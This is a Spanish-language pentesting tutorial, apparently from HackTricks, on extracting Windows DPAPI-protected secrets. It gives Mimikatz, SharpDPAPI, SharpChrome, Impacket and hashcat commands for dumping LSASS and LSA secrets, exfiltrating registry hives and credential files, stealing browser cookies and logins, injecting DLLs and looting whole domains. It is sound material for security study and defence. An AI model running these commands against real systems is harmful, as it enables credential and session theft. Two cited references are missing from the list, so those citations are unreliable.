# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI: extracción de contraseñas

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Qué es DPAPI

La API de protección de datos (DPAPI) se utiliza principalmente en el sistema operativo Windows para el **cifrado simétrico de claves privadas asimétricas**, aprovechando secretos del usuario o del sistema como una fuente importante de entropía. Este enfoque simplifica el cifrado para los desarrolladores, ya que les permite cifrar datos mediante una clave derivada de los secretos de inicio de sesión del usuario o, en el caso del cifrado del sistema, de los secretos de autenticación del dominio del sistema, lo que evita que los desarrolladores tengan que gestionar por sí mismos la protección de la clave de cifrado.

La forma más habitual de usar DPAPI es mediante las funciones **`CryptProtectData` y `CryptUnprotectData`** , que permiten a las aplicaciones cifrar y descifrar datos usando el contexto de seguridad del proceso que tiene la sesión iniciada. De forma predeterminada, solo el mismo usuario o contexto del sistema que cifró los datos puede descifrarlos.<sup>[[2]](#references)[[3]](#references)</sup>

Estas funciones también aceptan un **parámetro de entropía** opcional que se usa durante el cifrado y el descifrado. Para descifrar los datos protegidos con entropía opcional, se necesita ese mismo valor de entropía.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Generación de claves de usuario

DPAPI deriva un valor específico del usuario (a menudo denominado **preclave**) a partir de sus credenciales. La derivación exacta depende de la cuenta y de la versión del sistema operativo. Por ejemplo, Impacket prueba una ruta HMAC-SHA1 basada en el resumen SHA-1 de la contraseña en UTF-16LE, otra basada en el hash MD4/NT de la contraseña y una ruta derivada mediante PBKDF2-SHA256 para los usuarios protegidos. Por eso, las herramientas sin conexión a menudo pueden derivar el material necesario a partir de la contraseña en texto sin formato o de un hash NT disponible.<sup>[[2]](#references)[[10]](#references)</sup>

Esto es especialmente interesante porque, si un atacante consigue obtener el hash de la contraseña del usuario, puede:

- **Descifrar cualquier dato cifrado con DPAPI** usando la clave de ese usuario, sin necesidad de contactar con ninguna API
- Intentar **descifrar la contraseña** sin conexión para generar la clave DPAPI válida

DPAPI mantiene una o más **claves maestras** por usuario, en lugar de crear una clave maestra nueva para cada blob protegido. Cada clave maestra tiene un **GUID** (identificador único global), y el blob cifrado registra qué clave maestra lo protege.<sup>[[2]](#references)</sup>

Las claves maestras se almacenan en el directorio **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , donde `{SID}` es el identificador de seguridad del usuario. El archivo de clave maestra contiene material protegido por la **preclave** del usuario y, en el caso de los usuarios de dominio, material de recuperación protegido por una **clave de copia de seguridad del dominio**.<sup>[[2]](#references)</sup>

Ten en cuenta que la **clave de dominio que se usa para cifrar la clave maestra está en los controladores de dominio y nunca cambia**; por lo tanto, si un atacante tiene acceso al controlador de dominio, puede recuperar la clave de copia de seguridad del dominio y descifrar las claves maestras de todos los usuarios del dominio.<sup>[[2]](#references)</sup>

Los blobs cifrados contienen en sus encabezados el **GUID de la clave maestra** que se usó para cifrar los datos.

> [!TIP]
> Los blobs cifrados con DPAPI empiezan por **`01 00 00 00`**

Buscar claves maestras:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Así es como se ve un conjunto de claves maestras de un usuario:

![Qué es DPAPI - Generación de claves de usuario: así es como se vería un conjunto de claves maestras de un usuario](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Generación de claves de máquina/sistema

Esta es la clave que utiliza la máquina para cifrar datos. Se basa en el **secreto LSA DPAPI_SYSTEM**, que es una clave especial a la que solo puede acceder el usuario SYSTEM. Esta clave se utiliza para cifrar datos a los que debe poder acceder el propio sistema, como las credenciales de la máquina o los secretos de todo el sistema.<sup>[[2]](#references)</sup>

Ten en cuenta que estas claves **no tienen una copia de seguridad de dominio** , por lo que solo se puede acceder a ellas localmente:

- **Mimikatz** puede acceder a él volcando los secretos LSA con el comando: `mimikatz lsadump::secrets`
- El secreto se almacena en el registro, por lo que un administrador podría **modificar los permisos DACL para acceder a él**. La ruta del registro es: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- También es posible extraerlo sin conexión desde las colmenas del registro. Por ejemplo, como administrador en el equipo de destino, guarda las colmenas y exfiltralas:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Luego, en tu equipo de análisis, recupera de las colmenas el secreto LSA DPAPI_SYSTEM y úsalo para descifrar blobs de DPAPI con ámbito de máquina (por ejemplo, credenciales de aplicaciones protegidas por la máquina o perfiles Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Ejemplo de DPAPI específico de Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Datos protegidos por DPAPI

Entre los datos personales protegidos por DPAPI se incluyen:

- Credenciales de Windows
- Contraseñas y datos de autocompletado de Internet Explorer y Google Chrome
- Contraseñas de cuentas de correo electrónico y FTP internas para aplicaciones como Outlook y Windows Mail
- Contraseñas de carpetas compartidas, recursos, redes inalámbricas y Windows Vault, incluidas las claves de cifrado
- Contraseñas de conexiones a Escritorio remoto, .NET Passport y claves privadas para diversos fines de cifrado y autenticación
- Contraseñas de red administradas por el Administrador de credenciales y datos personales en aplicaciones que usan CryptProtectData, como Skype, MSN Messenger y otras
- Blobs cifrados dentro del registro
- ...

Los datos protegidos del sistema incluyen:
- Contraseñas de Wi-Fi
- ...

Las contraseñas de tareas programadas son un tema aparte relacionado con los secretos LSA. Una tarea registrada con el [tipo de inicio de sesión con contraseña](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) puede almacenar una contraseña para la recuperación de la cuenta de administrador local/SYSTEM; una tarea S4U o con token interactivo no demuestra que se haya guardado una contraseña. El principal y el tipo de inicio de sesión de una tarea son indicadores más fiables que su nombre de ejecución por sí solo.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opciones de extracción de claves maestras

- Si el usuario tiene privilegios de administrador de dominio, puede acceder a la **clave de copia de seguridad del dominio** para descifrar todas las claves maestras de usuario del dominio:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Con privilegios de administrador local, es posible **acceder a la memoria de LSASS** para extraer las claves maestras DPAPI de todos los usuarios conectados y la clave SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Si el usuario tiene privilegios de administrador local, puede acceder al **secreto LSA DPAPI_SYSTEM** para descifrar las claves maestras de la máquina:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Si se conoce la contraseña o el hash NTLM del usuario, se pueden **descifrar directamente las claves maestras del usuario**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Si tienes una sesión iniciada como el usuario, es posible solicitar al DC la **clave de copia de seguridad para descifrar las claves maestras mediante RPC**. Si eres administrador local y el usuario tiene una sesión iniciada, puedes **robar su token de sesión** para ello:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Enumerar el almacén de credenciales

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Acceder a datos cifrados con DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Buscar datos cifrados con DPAPI

Los **archivos protegidos** de los usuarios suelen estar en:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Comprueba también qué ocurre al cambiar `\Roaming\` por `\Local\` en las rutas anteriores.

Ejemplos de enumeración:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) puede encontrar blobs cifrados con DPAPI en el sistema de archivos, el registro y blobs B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Ten en cuenta que [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (del mismo repositorio) puede utilizarse para descifrar datos confidenciales protegidos con DPAPI, como las cookies.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Recetas rápidas para Chromium/Edge/Electron (SharpChrome)

- Usuario actual; descifrado interactivo de inicios de sesión y cookies guardados (también funciona con las cookies vinculadas a la aplicación de Chrome 127+ porque la clave adicional se obtiene del Administrador de credenciales del usuario al ejecutarse en su contexto):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Análisis sin conexión cuando solo tienes los archivos. Primero extrae la clave de estado AES de "Local State" del perfil y luego úsala para descifrar la base de datos de cookies:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Análisis de todo el dominio/remoto si tienes la clave de copia de seguridad de dominio DPAPI (PVK) y privilegios de administrador en el host de destino:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Si tienes la preclave/clave de credenciales DPAPI de un usuario (obtenida de LSASS), puedes omitir el descifrado de contraseñas e ir directamente al descifrado de los datos del perfil:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Notas
- Las versiones más recientes de Chrome/Edge pueden almacenar ciertas cookies mediante cifrado «App-Bound». No es posible descifrar sin conexión esas cookies específicas sin la clave adicional vinculada a la aplicación; ejecuta SharpChrome en el contexto del usuario de destino para recuperarla automáticamente. Consulta la publicación del blog de seguridad de Chrome a la que se hace referencia a continuación.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Acceder a claves y datos

- **Usa SharpDPAPI** para obtener credenciales de archivos cifrados con DPAPI de la sesión actual:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Obtén información de las credenciales** , como los datos cifrados y el guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Accede a las claves maestras**:

Descifra la clave maestra de un usuario solicitando la **clave de copia de seguridad del dominio** mediante RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

La herramienta **SharpDPAPI** también admite estos argumentos para descifrar claves maestras (observa que es posible usar `/rpc` para obtener la clave de copia de seguridad del dominio, `/password` para usar una contraseña en texto sin formato o `/pvk` para especificar un archivo de clave privada de dominio DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Descifra datos con una clave maestra**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

La herramienta **SharpDPAPI** también admite estos argumentos para descifrar `credentials|vaults|rdg|keepass|triage|blob|ps` (observa que es posible usar `/rpc` para obtener la clave de copia de seguridad del dominio, `/password` para usar una contraseña en texto sin formato, `/pvk` para especificar un archivo de clave privada de dominio DPAPI, `/unprotect` para usar la sesión del usuario actual...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Uso directo de una clave previa/clave de credenciales de DPAPI (no se necesita contraseña)

Si puedes volcar LSASS, Mimikatz suele exponer una clave DPAPI por inicio de sesión que se puede usar para descifrar las claves maestras del usuario sin conocer la contraseña en texto sin formato. Pasa este valor directamente a la herramienta:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Descifra datos con la **sesión del usuario actual**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Descifrado sin conexión con dpapi.py de Impacket

Si tienes el SID y la contraseña del usuario víctima (o el hash NT), puedes descifrar claves maestras DPAPI y blobs de Credential Manager completamente sin conexión usando dpapi.py de Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Identifica artefactos en el disco:
  - Blob(s) de Credential Manager: %APPDATA%\Microsoft\Credentials\<hex>
  - Clave maestra coincidente: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Si las herramientas de transferencia de archivos fallan, codifica los archivos en Base64 en el equipo y copia la salida:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Descifra la clave maestra con el SID y la contraseña o el hash del usuario:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Usa la clave maestra descifrada para descifrar el blob de credenciales:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Este flujo de trabajo suele recuperar credenciales de dominio guardadas por aplicaciones que usan Windows Credential Manager, incluidas cuentas administrativas (p. ej., `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Gestión de la entropía opcional («entropía de terceros»)

Algunas aplicaciones pasan un valor de **entropía** adicional a `CryptProtectData`. Sin este valor, el blob no se puede descifrar, aunque se conozca la clave maestra correcta. Por lo tanto, obtener la entropía es esencial cuando se buscan credenciales protegidas de este modo (p. ej., Microsoft Outlook y algunos clientes VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) es una DLL en modo usuario que intercepta las funciones DPAPI dentro del proceso de destino y registra de forma transparente cualquier entropía opcional proporcionada. Al ejecutar EntropyCapture en modo de **inyección de DLL** en procesos como `outlook.exe` o `vpnclient.exe`, se genera un archivo que vincula cada búfer de entropía con el proceso que lo llamó y el blob. La entropía capturada puede proporcionarse más adelante a **SharpDPAPI** (`/entropy:`) o a **Mimikatz** (`/entropy:<file>`) para descifrar los datos.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Descifrado de masterkeys sin conexión (Hashcat y DPAPISnoop)

Microsoft introdujo un formato de masterkey de **context 3** a partir de Windows 10 v1607 (2016). `hashcat` v6.2.6 (diciembre de 2023) añadió los modos de hash **22100** (masterkey DPAPI v1, contexto **22101** (contexto 1) y **22102** (contexto 3), que permiten descifrar contraseñas de usuario mediante GPU directamente desde el archivo masterkey. Por lo tanto, los atacantes pueden realizar ataques de diccionario o de fuerza bruta sin interactuar con el sistema objetivo.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) automatiza el proceso:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

La herramienta también puede analizar blobs de credenciales y de Vault, descifrarlos con claves obtenidas mediante cracking y exportar las contraseñas en texto sin cifrar.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Acceder a datos de otros equipos

En **SharpDPAPI y SharpChrome** , puedes indicar la opción **`/server:HOST`** para acceder a los datos de un equipo remoto. Por supuesto, debes poder acceder a ese equipo y, en el siguiente ejemplo, se supone que se conoce la **clave de cifrado de respaldo del dominio**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Conexión a la base de datos del servidor de informes SSRS

En un host de SQL Server Reporting Services (SSRS), `RSReportServer.config` puede contener un `<Dsn>` cifrado para la base de datos del servidor de informes.<sup>[[15]](#references)</sup> SSRS protege estos ajustes de conexión con una **clave de ámbito local del equipo**; las credenciales de los orígenes de datos de informes externos se cifran, en cambio, en la base de datos del servidor de informes con su clave simétrica.<sup>[[14]](#references)</sup>

En el caso descrito, el atacante extrajo el `Dsn` e intentó descifrar sus bytes, decodificados desde Base64, con `ProtectedData.Unprotect` y el ámbito `LocalMachine`.<sup>[[13]](#references)</sup>

Con acceso de lectura al archivo de configuración de SSRS en el equipo que lo protegió, localiza la ruta real de la instancia y examina el valor. La ruta de ejemplo corresponde a SSRS 2017 y versiones posteriores; la protección a nivel de equipo no requiere el contexto de la cuenta de servicio de SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Un `Dsn` vacío o ausente no proporciona nada que este método pueda descifrar.<sup>[[15]](#references)</sup> Una cadena de conexión descifrada **no** contiene necesariamente una contraseña reutilizable: SSRS puede usar su cuenta de servicio, o una cuenta de dominio configurada puede tener ajustes independientes de `LogonUser`, `LogonDomain` y `LogonCred`.<sup>[[15]](#references)</sup> Copiar únicamente el valor cifrado a otro equipo no le proporciona la clave de protección del host de origen.<sup>[[14]](#references)</sup>

Para conocer otras vías de acceso a SQL Server, consulta [Pruebas de penetración de MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Otras herramientas

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) es una herramienta que automatiza la extracción de todos los usuarios y equipos del directorio LDAP, así como la extracción por RPC de la clave de respaldo del controlador de dominio. A continuación, el script resuelve las direcciones IP de todos los equipos y ejecuta smbclient en cada uno para recuperar todos los blobs DPAPI de los usuarios y descifrarlo todo con la clave de respaldo del dominio.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Con la lista de equipos extraída de LDAP, puedes encontrar todas las subredes aunque no las conocieras !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) puede volcar automáticamente secretos protegidos por DPAPI. La versión 2.x incorporó:<sup>[[9]](#references)</sup>

* Recopilación paralela de blobs de cientos de hosts
* Análisis de **claves maestras del contexto 3** e integración automática del descifrado con Hashcat
* Compatibilidad con las cookies cifradas «App-Bound» de Chrome (consulta la siguiente sección)
* Un nuevo modo **`--snapshot`** para sondear repetidamente los endpoints y comparar los blobs recién creados 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) es un analizador en C# de archivos de claves maestras, credenciales y bóvedas que puede generar formatos de Hashcat/JtR y, opcionalmente, iniciar el descifrado de forma automática. Es totalmente compatible con los formatos de claves maestras de equipo y de usuario hasta Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Detecciones comunes

- Acceso a archivos en `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` y otros directorios relacionados con DPAPI.
    - Especialmente desde un recurso compartido de red como **C$** o **ADMIN$**.
- Uso de **Mimikatz**, **SharpDPAPI** o herramientas similares para acceder a la memoria de LSASS o volcar claves maestras.
- Evento **4662**: *Se realizó una operación en un objeto* : puede correlacionarse con el acceso al objeto **`BCKUPKEY`** .
- Evento **4673/4674** cuando un proceso solicita *SeTrustedCredManAccessPrivilege* (Administrador de credenciales)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Vulnerabilidades y cambios en el ecosistema de 2023-2025

* **CVE-2023-36004 – Suplantación del canal seguro de Windows DPAPI** (noviembre de 2023). Un atacante con acceso a la red podía engañar a un miembro del dominio para que recuperara una clave de copia de seguridad de DPAPI maliciosa, lo que permitía descifrar las claves maestras de los usuarios. Se corrigió en la actualización acumulativa de noviembre de 2023: los administradores deben asegurarse de que los controladores de dominio y las estaciones de trabajo tengan instaladas todas las actualizaciones.<sup>[[4]](#references)</sup>
* El cifrado de cookies «App-Bound» de **Chrome 127** (julio de 2024) sustituyó la protección heredada basada únicamente en DPAPI por una clave adicional almacenada en el **Administrador de credenciales** del usuario. El descifrado de cookies sin conexión ahora requiere tanto la clave maestra de DPAPI como la **clave vinculada a la aplicación y envuelta en GCM**. SharpChrome v2.3 y DonPAPI 2.x pueden recuperar la clave adicional cuando se ejecutan en el contexto del usuario.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Caso práctico: Zscaler Client Connector: entropía personalizada derivada del SID

Zscaler Client Connector almacena varios archivos de configuración en `C:\ProgramData\Zscaler` (p. ej., `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Cada archivo está cifrado con **DPAPI (ámbito de equipo)** , pero el proveedor proporciona **entropía personalizada** que se *calcula en tiempo de ejecución* en lugar de almacenarse en el disco.<sup>[[1]](#references)</sup>

La entropía se reconstruye a partir de dos elementos:

1. Un secreto codificado de forma fija dentro de `ZSACredentialProvider.dll`.
2. El **SID** de la cuenta de Windows a la que pertenece la configuración.

El algoritmo implementado por la DLL equivale a:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Como el secreto está integrado en una DLL que se puede leer desde el disco, **cualquier atacante local con privilegios SYSTEM puede regenerar la entropía para cualquier SID** y descifrar los blobs sin conexión:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

El descifrado revela la configuración JSON completa, incluidas todas las **comprobaciones de postura del dispositivo** y sus valores esperados; información muy valiosa al intentar eludir las comprobaciones del lado del cliente.

> CONSEJO: los demás artefactos cifrados (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) están protegidos con DPAPI **sin** entropía (`16` bytes cero). Por lo tanto, se pueden descifrar directamente con `ProtectedData.Unprotect` una vez obtenidos los privilegios SYSTEM.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Synacktiv: ¿Deberías confiar en tu confianza cero? Cómo eludir las comprobaciones de postura de Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Secretos de DPAPI. Análisis de seguridad y recuperación de datos en DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Lectura de secretos cifrados con DPAPI mediante Mimikatz y C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004: vulnerabilidad de suplantación de Windows DPAPI (interfaz de programación de aplicaciones de protección de datos)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Mejora de la seguridad de las cookies de Chrome en Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: extracción sencilla de entropía opcional de DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Notas de la versión de hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop: repositorio de GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1: página del proyecto en PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket: dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: abuso de ACL de AD, descifrado de Argon2 de KeePassXC y descifrado de DPAPI para obtener acceso de administrador del controlador de dominio](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome: uso y opciones](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI en acción: uso de la IA en ataques reales contra organizaciones](https://securelist.com/tr/cyberstrikeai-attacks/121715)
